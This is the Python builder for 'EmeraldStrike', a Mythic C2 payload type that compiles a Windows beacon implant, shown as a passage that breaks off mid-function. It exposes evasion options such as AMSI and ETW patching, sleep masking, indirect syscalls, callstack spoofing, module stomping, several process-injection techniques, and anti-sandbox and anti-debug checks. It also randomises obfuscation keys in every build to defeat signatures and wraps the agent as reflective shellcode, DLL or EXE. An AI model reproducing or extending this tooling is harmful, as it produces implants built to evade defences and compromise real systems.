import pathlib
import os
import sys
import json
import shutil
import tempfile
import asyncio
import zipfile
import logging
import io
import secrets
import base64 as b64mod
from datetime import datetime, timedelta, timezone

from mythic_container.PayloadBuilder import *
from mythic_container.MythicCommandBase import *
from mythic_container.MythicRPC import *

logger = logging.getLogger("emeraldstrike.builder")

# Shared config renderer + RDI assembler (build/esbuild.py, package level) -
# single source of truth for config stamping; the same module backs the
# standalone CLI (build/build.py). agent_code/ has no esbuild.py or build.py
# in the v2 layout; the renderer lives one directory up from agent_functions.
# Imports cleanly without mythic_container.
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent / "build"))
import esbuild

# ---- mythic_container 0.2.11rc5 compat shim (P5 v4 container hardening) ---
# 0.2.11rc5's BuildParameter predates the group_name / supported_os /
# ui_position / hide_conditions fields and ships no HideCondition class, but
# the Mythic server this container targets (v3.4.36, recv_pt_sync.go) reads
# all of them straight off the payload-type sync message. Patch the pinned
# class here instead of forking requirements.txt, so parameter grouping and
# conditional visibility survive the pin. If the pin is ever bumped to a
# mythic_container that natively supports these fields, delete this block.
from enum import Enum as _Enum

if not hasattr(BuildParameter, "_emeraldstrike_pinned_shim"):

    class HideConditionOperand(_Enum):
        # operand strings per the server contract: eq, neq, in, nin
        EQ = "eq"
        NotEQ = "neq"
        In = "in"
        NotIn = "nin"

    class HideCondition:
        def __init__(self, name, operand, value, choices=None):
            self.name = name
            self.operand = (
                operand.value if isinstance(operand, HideConditionOperand)
                else str(operand)
            )
            self.value = value
            self.choices = choices

        def to_json(self):
            return {
                "name": self.name,
                "operand": self.operand,
                "value": self.value,
                "choices": self.choices,
            }

    _orig_bp_init = BuildParameter.__init__
    _orig_bp_to_json = BuildParameter.to_json

    def _patched_bp_init(self, *args, **kwargs):
        self.group_name = kwargs.pop("group_name", "") or ""
        self.supported_os = kwargs.pop("supported_os", None)
        self.ui_position = kwargs.pop("ui_position", 0)
        self.hide_conditions = kwargs.pop("hide_conditions", None)
        _orig_bp_init(self, *args, **kwargs)

    def _patched_bp_to_json(self):
        data = _orig_bp_to_json(self)
        data["group_name"] = self.group_name
        data["supported_os"] = self.supported_os
        data["ui_position"] = self.ui_position
        data["hide_conditions"] = (
            [h.to_json() for h in self.hide_conditions]
            if self.hide_conditions is not None
            else None
        )
        return data

    BuildParameter.__init__ = _patched_bp_init
    BuildParameter.to_json = _patched_bp_to_json
    BuildParameter._emeraldstrike_pinned_shim = True
# ---- end compat shim ------------------------------------------------------



async def _run_with_timeout(proc, timeout, label):
    try:
        return await asyncio.wait_for(proc.communicate(), timeout=timeout)
    except asyncio.TimeoutError:
        proc.kill()
        raise RuntimeError(f"{label} timed out after {timeout}s")


def _make_env():
    env = os.environ.copy()
    extra = [d for d in ["/usr/bin", "/usr/local/bin"] if os.path.isdir(d)]
    if extra:
        env["PATH"] = os.pathsep.join(extra) + os.pathsep + env.get("PATH", "")
    return env


class EmeraldStrike(PayloadType):
    name = "emeraldstrike"
    file_extension = "bin"
    author = "@Lavender-exe"
    supported_os = [SupportedOS.Windows]
    wrapper = False
    wrapped_payloads = []
    note = "CS 4.13-compatible PIC beacon agent with UDRL, sleepmask, and BOF support."
    supports_dynamic_loading = True
    c2_profiles = ["http", "smb", "azure_blob"]
    mythic_encrypts = True
    translation_container = "EmeraldStrikeTranslator"
    semver = "2.3.0"

    agent_path = pathlib.Path(__file__).resolve().parent.parent
    agent_icon_path = agent_path / "assets" / "emeraldstrike_logo.png"
    agent_code_path = agent_path / "agent_code"

    build_parameters = [
        BuildParameter(
            name="output_type",
            group_name="Main",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["bin", "dll", "exe"],
            default_value="bin",
            description="Output format: bin (raw PIC shellcode), dll (Windows DLL), exe (Windows EXE)",
        ),
        BuildParameter(
            name="architecture",
            group_name="Main",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["x64", "x86"],
            default_value="x64",
            description="Target architecture",
        ),
        BuildParameter(
            name="debug",
            group_name="Main",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Include debug output",
        ),
        BuildParameter(
            name="http_library",
            group_name="Main",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["wininet", "winhttp"],
            default_value="wininet",
            description="HTTP library: WinInet (IE/Edge stack) or WinHTTP",
        ),
        BuildParameter(
            name="loader_type",
            group_name="UDRL",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["reflective", "udrl-vs"],
            default_value="reflective",
            description="Loader type: reflective (default; RDI stage-0 bootstrap + XOR-encrypted agent DLL) or udrl-vs (User Defined Reflective Loader kit)",
        ),
        BuildParameter(
            name="udrl_vs_file",
            group_name="UDRL",
            parameter_type=BuildParameterType.File,
            description="UDRL-VS kit ZIP (loader/ + mask/ with Makefiles and sources)",
            required=False,
            hide_conditions=[
                HideCondition(name="loader_type", operand=HideConditionOperand.NotEQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            # Prebuilt kit loader bin for the udrl-vs shellcode artifact.
            # The blob is `kit bin || dll` per the CS BEACON_RDLL_GENERATE
            # contract: loader first, the agent PE appended at the loader's
            # end - the kit locates the PE purely positionally (no egg).
            name="udrl_kit",
            group_name="UDRL",
            parameter_type=BuildParameterType.File,
            description="Prebuilt UDRL kit loader bin (ST11 loader/bin/udrl.x64.bin shape). The udrl-vs shellcode artifact is kit_bin || agent_dll. Falls back to the tree default agent_code/loader/bin/udrl.x64.bin when not uploaded.",
            required=False,
            hide_conditions=[
                HideCondition(name="loader_type", operand=HideConditionOperand.NotEQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            name="sleep_mask",
            group_name="Evasion",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["none", "default", "ekko"],
            default_value="default",
            description="Sleep mask: none (plain sleep), default (XOR mask), ekko (timer-queue ROP chain, x64 only)",
            hide_conditions=[
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            name="injection_technique",
            group_name="Evasion",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["crt", "apc", "section", "cascade", "custom"],
            default_value="crt",
            description="Injection technique: CRT (CreateRemoteThread), APC (Early Bird), Section (NtCreateSection), Custom (Operator Defined), Cascade (Early Cascade shim-callback hijack; requires spawning a suspended target - use with the spawn command)",
        ),
        BuildParameter(
            name="cleanup",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Free the initial shellcode allocation after the agent is loaded (stage.cleanup)",
            hide_conditions=[
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            name="stomppe",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Zero the PE headers of the agent DLL in memory after loading (stage.stomppe)",
        ),
        BuildParameter(
            name="obfuscate",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Obfuscate the agent DLL in memory: XOR non-executable sections on load (stage.obfuscate)",
        ),
        BuildParameter(
            name="userwx",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Allow RWX memory for agent allocations (stage.userwx). When false, uses RW then flips to RX.",
        ),
        BuildParameter(
            name="smartinject",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Use RW→RX split permissions for process injection instead of RWX (stage.smartinject)",
        ),
        BuildParameter(
            name="patch_amsi",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Patch AMSI at agent init",
        ),
        BuildParameter(
            name="patch_etw",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Patch ETW at agent init",
        ),
        BuildParameter(
            name="beacon_gate",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Route Win32 API calls through sleepmask ROP chain for CFG compatibility and stack spoofing (requires UDRL sleepmask)",
            hide_conditions=[
                HideCondition(name="loader_type", operand=HideConditionOperand.NotEQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            name="indirect_syscalls",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="HellsHall indirect syscalls: resolve SSNs from ntdll, execute via random syscall instruction addresses. Bypasses usermode hooks.",
        ),
        BuildParameter(
            name="hash_resolution",
            group_name="Evasion",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["dynamic", "static"],
            default_value="dynamic",
            description="Syscall hash resolution: dynamic (CRC32B computed at runtime from XOR-obfuscated names, no hash constants in the binary) or static (build-time constants)",
            hide_conditions=[
                HideCondition(name="indirect_syscalls", operand=HideConditionOperand.EQ, value=False),
            ],
        ),
        BuildParameter(
            name="callstack_spoof",
            group_name="Evasion",
            parameter_type=BuildParameterType.ChooseOne,
            choices=["none", "wmi", "rpc", "custom"],
            default_value="none",
            description="Callstack spoofing (x64 only): none (disabled), wmi (WMI callback chain), rpc (RPC dispatch chain), custom (operator-defined module)",
            hide_conditions=[
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            name="callstack_spoof_module",
            group_name="Evasion",
            parameter_type=BuildParameterType.String,
            default_value="",
            required=False,
            description="Custom module name for callstack spoofing frame sources (e.g. 'combase.dll'). Only used when callstack_spoof=custom.",
            hide_conditions=[
                HideCondition(name="callstack_spoof", operand=HideConditionOperand.NotEQ, value="custom"),
            ],
        ),
        BuildParameter(
            name="module_stomp",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Module stomping (x64 only): load a signed sacrifice DLL and copy the agent into its .text section so all return addresses point into a file-backed, signed module.",
            hide_conditions=[
                HideCondition(name="architecture", operand=HideConditionOperand.NotEQ, value="x64"),
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
            ],
        ),
        BuildParameter(
            name="module_overload",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Module overloading (x64 only, requires module_stomp): map the sacrifice via raw NtCreateSection(SEC_IMAGE) + NtMapViewOfSection - no LoadLibraryW, no VEH, no debug registers. Newer and less battle-tested than the default VEH stomp path.",
            hide_conditions=[
                HideCondition(name="architecture", operand=HideConditionOperand.NotEQ, value="x64"),
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
                HideCondition(name="module_stomp", operand=HideConditionOperand.EQ, value=False),
                HideCondition(name="module_shift", operand=HideConditionOperand.EQ, value=True),
            ],
        ),
        BuildParameter(
            name="module_shift",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Module shifting (x64 only): extends module stomping with a backup of the sacrifice region (restored on agent exit, erasing the Modified-Code IoC) and an optional pad offset so the section's first page still matches disk.",
            hide_conditions=[
                HideCondition(name="architecture", operand=HideConditionOperand.NotEQ, value="x64"),
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
                HideCondition(name="module_stomp", operand=HideConditionOperand.EQ, value=False),
                HideCondition(name="module_shift", operand=HideConditionOperand.EQ, value=False),
                HideCondition(name="module_overload", operand=HideConditionOperand.EQ, value=True),
            ],
        ),
        BuildParameter(
            name="module_shift_pad",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=True,
            description="Leave the first 0x200 bytes of the sacrifice section original when module shifting (mimics benign partial-overwrite behavior)",
            hide_conditions=[
                HideCondition(name="module_shift", operand=HideConditionOperand.NotEQ, value="True"),
            ],
        ),
        BuildParameter(
            name="shift_bootstrap",
            group_name="Evasion",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Shift-and-restore bootstrap (x64 only): run execute-assembly/BOF bootstraps inside a shifted DLL section in-process and restore the original bytes afterwards - zero residual artifacts, no sacrifice process.",
            hide_conditions=[
                HideCondition(name="architecture", operand=HideConditionOperand.NotEQ, value="x64"),
                HideCondition(name="loader_type", operand=HideConditionOperand.EQ, value="udrl-vs"),
                HideCondition(name="module_shift", operand=HideConditionOperand.EQ, value=False),
            ],
        ),
        # ── Guardrails ──
        BuildParameter(
            name="guardrail_pre_sleep",
            group_name="Guardrails",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Pre-sleep: native delay before any C2 contact (requires pre_sleep_seconds > 0)",
        ),
        BuildParameter(
            name="pre_sleep_seconds",
            group_name="Guardrails",
            parameter_type=BuildParameterType.String,
            default_value="0",
            description="Seconds to sleep before first C2 contact (0 = disabled). Used by guardrail_pre_sleep.",
        ),
        BuildParameter(
            name="guardrail_computational_delay",
            group_name="Guardrails",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Computational delay: Fibonacci QPC-timed loop (3s of real wall-clock CPU work, defeats sandbox fast-forward)",
        ),
        BuildParameter(
            name="guardrail_anti_debug",
            group_name="Guardrails",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Anti-debug: PEB BeingDebugged + NtQueryInformationProcess debug port/object checks",
        ),
        BuildParameter(
            name="guardrail_domain_joined",
            group_name="Guardrails",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Domain-joined: exit if the host is not joined to an Active Directory domain",
        ),
        BuildParameter(
            name="guardrail_anti_sandbox",
            group_name="Guardrails",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Anti-sandbox: uptime > 30min, screen >= 1024x768, username/computer blocklist, file heuristics",
        ),
        BuildParameter(
            name="guardrail_anti_emulation",
            group_name="Guardrails",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            description="Anti-emulation: timing, 1M failed CloseHandle, env consistency, NUMA alloc, 100M CPU burn, 256MB large alloc",
        ),
    ]

    build_steps = [
        BuildStep(step_name="Gathering", step_description="Copying agent source"),
        BuildStep(step_name="Configuring", step_description="Stamping config into agent"),
        BuildStep(step_name="Compiling", step_description="Building PIC shellcode"),
        BuildStep(step_name="Wrapping", step_description="Producing final artifact"),
    ]

    # mythic_container 0.2.11rc5's PayloadType.to_json() does not emit a
    # "semver" key, but the Mythic server sync handler (recv_pt_sync.go,
    # v3.4.36) reads `json:"semver"` straight off the sync message - without
    # this override the agent's semver never reaches the server. Additive:
    # older servers ignore the extra key.
    def to_json(self):
        data = super().to_json()
        data["semver"] = self.semver
        return data

    def _build_metadata(self, output_type: str, arch: str, extra: dict = None) -> dict:
        """Payload build metadata for the v4 container spec.

        0.2.11rc5's BuildResponse has no dedicated build_metadata field yet,
        so the dict is (a) attached to the response as a forward-compatible
        attribute that matches the future BuildResponse(build_metadata=...)
        kwarg name, and (b) serialized into build_stdout, which the pinned
        container persists and shows the operator. Older Mythic servers that
        ignore unknown fields lose nothing.
        """
        meta = {
            "agent": self.name,
            "semver": self.semver,
            "output_type": output_type,
            "architecture": arch,
            "mythic_container_version": getattr(
                __import__("mythic_container"), "containerVersion", None),
            "built_utc": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        }
        if extra:
            meta.update(extra)
        return meta

    async def build(self) -> BuildResponse:
        resp = BuildResponse(status=BuildStatus.Success)

        try:
            output_type = self.get_parameter("output_type")
            arch = self.get_parameter("architecture")
            debug = self.get_parameter("debug")

            agent_build_path = tempfile.mkdtemp()
            src_path = str(self.agent_code_path)
            dst_path = os.path.join(agent_build_path, "agent_code")
            shutil.copytree(src_path, dst_path)

            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid,
                StepName="Gathering",
                StepStdout="Copied agent source to build directory",
                StepSuccess=True,
            ))

            # Extract C2 config
            c2_profile_name = ""
            c2_params = {}
            for c2 in self.c2info:
                c2_profile_name = c2.get_c2profile()["name"]
                c2_params = c2.get_parameters_dict()
                break

            blob_provision = None
            if c2_profile_name == "azure_blob":
                # Provision the per-payload container + SAS via the C2 profile's
                # generate_config RPC. The account key never leaves the server;
                # only the endpoint/container/SAS are stamped into the agent.
                blob_provision = await self._provision_azure_blob(c2_params)
                await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                    PayloadUUID=self.uuid,
                    StepName="Gathering",
                    StepStdout=(
                        f"Provisioned Azure container: {blob_provision['container_name']}\n"
                        f"Endpoint: {blob_provision['host']}\n"
                        f"SAS expiry: {c2_params.get('killdate') or 'build+28d (default)'}\n"
                        f"SAS permissions: read, write, list, add, create, delete"
                    ),
                    StepSuccess=True,
                ))

            config_h_path = os.path.join(dst_path, "include", "config.h")

            selected_cmds = {c.lower() for c in self.commands.get_commands()}

            # Commands replaced by BOF redirects via inline_execute (c5bb5c3).
            # Their C++ implementations are still on disk but must not be
            # compiled in -- the Mythic-side .py files now load a .o BOF
            # and redirect the task to inline_execute at tasking time.
            _BOF_REPLACED = {
                "arp", "clipboard", "dns", "domaininfo", "env",
                "localgroup", "psgrep", "route", "services",
                "uptime", "windowlist",
            }
            selected_cmds -= _BOF_REPLACED

            # Determine build mode early; UDRL needs mask built before config stamp
            try:
                loader_type = self.get_parameter("loader_type")
            except Exception:
                loader_type = "reflective"

            is_udrl = loader_type == "udrl-vs"

            if loader_type == "reflective" and arch != "x64":
                raise Exception(
                    "The reflective RDI loader requires the x64 architecture "
                    "(the stage-0 entry is win64 nasm)"
                )

            if is_udrl and arch != "x64":
                # The ST11 kit ships an x64 loader only (Stardust.asm x64).
                raise Exception(
                    "The udrl-vs loader is x64-only (the kit loader bin is "
                    "built from x64 PIC asm); choose architecture=x64 or the "
                    "reflective loader"
                )

            # Build sleepmask COFF if UDRL mode. Must happen before config stamp.
            sleepmask_coff_define = ""
            if is_udrl:
                mask_coff_bytes = await self._build_sleepmask_coff(arch, agent_build_path)
                if mask_coff_bytes:
                    coff_hex = ", ".join(f"0x{b:02x}" for b in mask_coff_bytes)
                    sleepmask_coff_define = (
                        f"static const unsigned char SLEEPMASK_COFF[] = {{ {coff_hex} }};\n"
                        f"#define SLEEPMASK_COFF_SIZE {len(mask_coff_bytes)}"
                    )
                    logger.info(f"Sleepmask COFF embedded: {len(mask_coff_bytes)} bytes")
                else:
                    logger.warning("Sleepmask COFF build failed or not found; sleep will use plain Sleep()")

            # Build CLR bootstrap PIC stub for fork-and-run execute_assembly
            clr_bootstrap_define = ""
            clr_bootstrap_bytes = await self._build_clr_bootstrap(arch, dst_path)
            if clr_bootstrap_bytes:
                clr_hex = ", ".join(f"0x{b:02x}" for b in clr_bootstrap_bytes)
                clr_bootstrap_define = (
                    f"static const unsigned char CLR_BOOTSTRAP_BYTES[] = {{ {clr_hex} }};\n"
                    f"#define CLR_BOOTSTRAP_SIZE {len(clr_bootstrap_bytes)}"
                )
                logger.info(f"CLR bootstrap embedded: {len(clr_bootstrap_bytes)} bytes")
            else:
                logger.info("CLR bootstrap not built; fork-and-run execute_assembly disabled")

            # Build BOF bootstrap PIC stub for fork-and-run inline_execute
            bof_bootstrap_define = ""
            bof_bootstrap_bytes = await self._build_bof_bootstrap(arch, dst_path)
            if bof_bootstrap_bytes:
                bof_hex = ", ".join(f"0x{b:02x}" for b in bof_bootstrap_bytes)
                bof_bootstrap_define = (
                    f"static const unsigned char BOF_BOOTSTRAP_BYTES[] = {{ {bof_hex} }};\n"
                    f"#define BOF_BOOTSTRAP_SIZE {len(bof_bootstrap_bytes)}"
                )
                logger.info(f"BOF bootstrap embedded: {len(bof_bootstrap_bytes)} bytes")
            else:
                logger.info("BOF bootstrap not built; fork-and-run inline_execute disabled")

            # Render the stamped config.h through the shared renderer
            # (build/esbuild.py + agent_code/templates/config.h.j2) — same
            # jinja2+pydantic pipeline as the standalone build.py CLI.
            cfg = self._esbuild_config(
                c2_profile_name, c2_params, blob_provision, selected_cmds, loader_type,
                sleepmask_coff_define, clr_bootstrap_define, bof_bootstrap_define,
            )
            config_content = esbuild.render_config(cfg)

            with open(config_h_path, "w") as f:
                f.write(config_content)

            commands = list(selected_cmds)
            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid,
                StepName="Configuring",
                StepStdout=f"Config stamped: {c2_profile_name} transport, {len(commands)} commands"
                           + (f", sleepmask COFF {len(mask_coff_bytes)} bytes" if is_udrl and mask_coff_bytes else ""),
                StepSuccess=True,
            ))
            # ── P2 W3 migrate: embed the RDI bootstrap before the DLL build ──
            # cmd_migrate.cc includes es_bootstrap.h (ES_BOOTSTRAP_BYTES +
            # ES_BOOTSTRAP_SIZE) so the DLL can re-compose
            # [bootstrap][descriptor][XOR image] for a target process. The
            # bootstrap is built FIRST (make rdi-x64 -> bin/es_rdi.x64.bin),
            # rendered through the shared renderer, and written into
            # include/ BEFORE `make dll-x64` compiles the agent. Only when
            # migrate is in the selected command set (the header is dead
            # weight otherwise). x64 only: the rdi entry is win64 nasm.
            if "migrate" in selected_cmds:
                if arch != "x64":
                    raise Exception(
                        "migrate requires the x64 architecture "
                        "(the RDI stage-0 bootstrap is win64 nasm)"
                    )
                migrate_bootstrap = await self._build_rdi_bootstrap(arch, dst_path)
                if migrate_bootstrap is None:
                    raise Exception("RDI bootstrap build failed (migrate needs es_bootstrap.h)")
                es_bootstrap_h = os.path.join(dst_path, "include", "es_bootstrap.h")
                with open(es_bootstrap_h, "w") as f:
                    f.write(esbuild.render_bootstrap_header(migrate_bootstrap))
                logger.info(
                    f"es_bootstrap.h rendered: {len(migrate_bootstrap)} bootstrap bytes "
                    f"-> {os.path.relpath(es_bootstrap_h, dst_path)}"
                )
                await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                    PayloadUUID=self.uuid,
                    StepName="Configuring",
                    StepStdout=f"es_bootstrap.h rendered for migrate: {len(migrate_bootstrap)} bootstrap bytes",
                    StepSuccess=True,
                ))

            # Both loader types compile the agent as a DLL: reflective embeds
            # it XOR-encrypted behind the RDI stage-0 bootstrap; udrl-vs links
            # it after the kit loader.
            make_target = f"dll-{arch}"

            # ── Per-build randomisation ──
            # Every payload gets a fresh string-cipher keystream (OBF_XK/XM)
            # and a fresh salt seed (OBF_SALT) so no two builds share byte
            # sequences - generic static signatures anchored on one build's
            # bytes never match another build. XM must be odd so the
            # (XK + i*XM) & 0xFF keystream runs a full 256-byte period.
            obf_xk = secrets.randbelow(254) + 1          # 1..254, nonzero
            obf_xm = secrets.randbelow(127) * 2 + 1      # odd 1..253
            obf_salt = secrets.randbits(32) or 0xB16B00B5
            rand_defines = (
                f"-DOBF_XK=0x{obf_xk:02x} -DOBF_XM=0x{obf_xm:02x} "
                f"-DOBF_SALT=0x{obf_salt:08x}"
            )

            os.makedirs(os.path.join(dst_path, "bin", "obj"), exist_ok=True)

            proc = await asyncio.create_subprocess_exec(
                "make", make_target,
                f"DEFINES=-DDEBUG {rand_defines}" if debug else f"DEFINES={rand_defines}",
                cwd=dst_path,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            stdout_bytes, stderr_bytes = await _run_with_timeout(proc, 600, "make compile")
            stdout_text = stdout_bytes.decode(errors="replace")
            stderr_text = stderr_bytes.decode(errors="replace")

            if proc.returncode != 0:
                resp.status = BuildStatus.Error
                resp.build_stderr = stderr_text
                resp.build_message = f"Compilation failed:\n{stdout_text}\n{stderr_text}"
                await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                    PayloadUUID=self.uuid,
                    StepName="Compiling",
                    StepStdout=stdout_text,
                    StepStderr=stderr_text,
                    StepSuccess=False,
                ))
                return resp

            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid,
                StepName="Compiling",
                StepStdout=stdout_text,
                StepSuccess=True,
            ))

            # ── Artifact shapes (P2 spec) ──────────────────────────────────
            # Every shape starts from the compiled agent DLL:
            #   dll   -> the DLL itself (no wrapper, no bootstrap, no kit)
            #   bin   -> reflective: bootstrap || 16-byte descriptor || XOR(dll)
            #            udrl-vs:   kit bin || dll (CS BEACON_RDLL_GENERATE
            #            contract: loader first, PE appended at the loader's
            #            end, located purely positionally - no egg)
            #   exe   -> the zero-RWX PE wrapper around the bin blob
            #            (build_wrapper_c; NOT a P2 gate, kept callable)
            dll_path = os.path.join(dst_path, "bin", f"emeraldstrike.{arch}.dll")
            with open(dll_path, "rb") as f:
                dll_bytes = f.read()

            if output_type == "dll":
                # The plain DLL artifact: the v2 agent's DllMain drives the
                # beacon protocol as soon as a host loader maps the image
                # (harness LoadLibrary, migrate, sRDI), so no stage-0 logic
                # is needed on this path.
                resp.payload = dll_bytes
                resp.build_message = f"EmeraldStrike {arch} DLL: {len(dll_bytes)} bytes"

            elif is_udrl:
                kit_bin = await self._resolve_udrl_kit_bin(arch)
                # CS BEACON_RDLL egg: the loader's GetAllocationInfo scans for
                # AB CD EF x2 to find its own end; without it the scan runs off
                # the allocation and crashes before the beacon handoff.
                blob = kit_bin + b"\xab\xcd\xef\xab\xcd\xef" + dll_bytes
                logger.info(
                    f"UDRL-VS blob: {len(kit_bin)} kit + {len(dll_bytes)} DLL "
                    f"= {len(blob)} bytes"
                )

                if output_type == "exe":
                    wrapped = await self._wrap_in_pe(blob, "exe", arch, agent_build_path, debug)
                    if wrapped is None:
                        resp.status = BuildStatus.Error
                        resp.build_message = "UDRL-VS PE wrapping failed"
                        await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                            PayloadUUID=self.uuid,
                            StepName="Wrapping",
                            StepStdout="UDRL-VS PE wrapping failed",
                            StepSuccess=False,
                        ))
                        return resp
                    resp.payload = wrapped
                    resp.build_message = f"EmeraldStrike {arch} UDRL-VS exe: {len(wrapped)} bytes"
                else:
                    resp.payload = blob
                    resp.build_message = f"EmeraldStrike {arch} UDRL-VS shellcode: {len(blob)} bytes"

            else:
                # Reflective mode (default): build the RDI stage-0 bootstrap
                # and assemble `bootstrap || descriptor || xor(dll)`.
                bootstrap = await self._build_rdi_bootstrap(arch, dst_path)
                if bootstrap is None:
                    resp.status = BuildStatus.Error
                    resp.build_message = "RDI bootstrap build failed"
                    await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                        PayloadUUID=self.uuid,
                        StepName="Wrapping",
                        StepStdout="RDI bootstrap build failed",
                        StepSuccess=False,
                    ))
                    return resp

                rdi_blob = esbuild.assemble_rdi(bootstrap, dll_bytes)
                logger.info(
                    f"RDI blob assembled: {len(bootstrap)} bootstrap + "
                    f"{esbuild.RDI_DESCRIPTOR_SIZE} descriptor + {len(dll_bytes)} "
                    f"XOR'd DLL = {len(rdi_blob)} bytes"
                )

                if output_type == "exe":
                    wrapped = await self._wrap_in_pe(rdi_blob, "exe", arch, agent_build_path, debug)
                    if wrapped is None:
                        resp.status = BuildStatus.Error
                        resp.build_message = "RDI PE wrapping failed"
                        await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                            PayloadUUID=self.uuid,
                            StepName="Wrapping",
                            StepStdout="RDI PE wrapping failed",
                            StepSuccess=False,
                        ))
                        return resp
                    resp.payload = wrapped
                    resp.build_message = f"EmeraldStrike {arch} reflective exe: {len(wrapped)} bytes"
                else:
                    resp.payload = rdi_blob
                    resp.build_message = f"EmeraldStrike {arch} reflective RDI blob: {len(rdi_blob)} bytes"

            ext_map = {"bin": "bin", "exe": "exe", "dll": "dll"}
            resp.updated_filename = f"emeraldstrike.{ext_map.get(output_type, 'bin')}"

            # v4 container spec: report build metadata. The c2 profile name is
            # included so the artifact can be traced back to its profile.
            build_meta = self._build_metadata(
                output_type, arch, extra={
                    "c2_profile": c2_profile_name,
                    "loader_type": loader_type,
                    "artifact_size_bytes": len(resp.payload or b""),
                    "filename": resp.updated_filename,
                },
            )
            # Forward-compatible attr: matches the future
            # BuildResponse(build_metadata=...) kwarg in newer containers.
            resp.build_metadata = build_meta
            resp.build_stdout = (resp.build_stdout + "\n" if resp.build_stdout else "") + \
                "build_metadata: " + json.dumps(build_meta, sort_keys=True)

            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid,
                StepName="Wrapping",
                StepStdout=resp.build_message,
                StepSuccess=True,
            ))

        except Exception as e:
            resp.status = BuildStatus.Error
            resp.build_stderr = str(e)
            resp.build_message = f"Build error: {str(e)}"

        return resp

    def _esbuild_config(self, c2_profile, c2_params, blob_provision,
                        selected_cmds, loader_type,
                        sleepmask_coff_define, clr_bootstrap_define,
                        bof_bootstrap_define):
        """Map the Mythic build params onto the shared esbuild.Config.

        Same data sources as the retired %PLACEHOLDER% stamping path: the
        renderer (esbuild.render_config) produces a byte-identical config.h
        for identical inputs."""
        aes_key = b"\x00" * 32
        aes_psk = c2_params.get("AESPSK", {})
        if isinstance(aes_psk, dict) and aes_psk.get("enc_key"):
            aes_key = b64mod.b64decode(aes_psk["enc_key"])[:32].ljust(32, b"\x00")
        elif isinstance(aes_psk, str) and aes_psk not in ("", "none"):
            try:
                aes_key = b64mod.b64decode(aes_psk)[:32].ljust(32, b"\x00")
            except Exception:
                pass

        def param(name, default):
            try:
                value = self.get_parameter(name)
                return value if value is not None else default
            except Exception:
                return default

        headers = c2_params.get("headers", {})
        if isinstance(headers, str):
            try:
                headers = json.loads(headers)
            except Exception:
                headers = {}
        if not isinstance(headers, dict):
            headers = {}
        ua = headers.get("User-Agent", c2_params.get("USER_AGENT", "Mozilla/5.0"))

        spoof_mode = param("callstack_spoof", "none")
        if loader_type == "udrl-vs":
            spoof_mode = "none"
        module_stomp = param("module_stomp", False)
        if loader_type == "udrl-vs":
            module_stomp = False

        return esbuild.Config(
            uuid=self.uuid,
            aes_key=aes_key,
            transport=c2_profile,
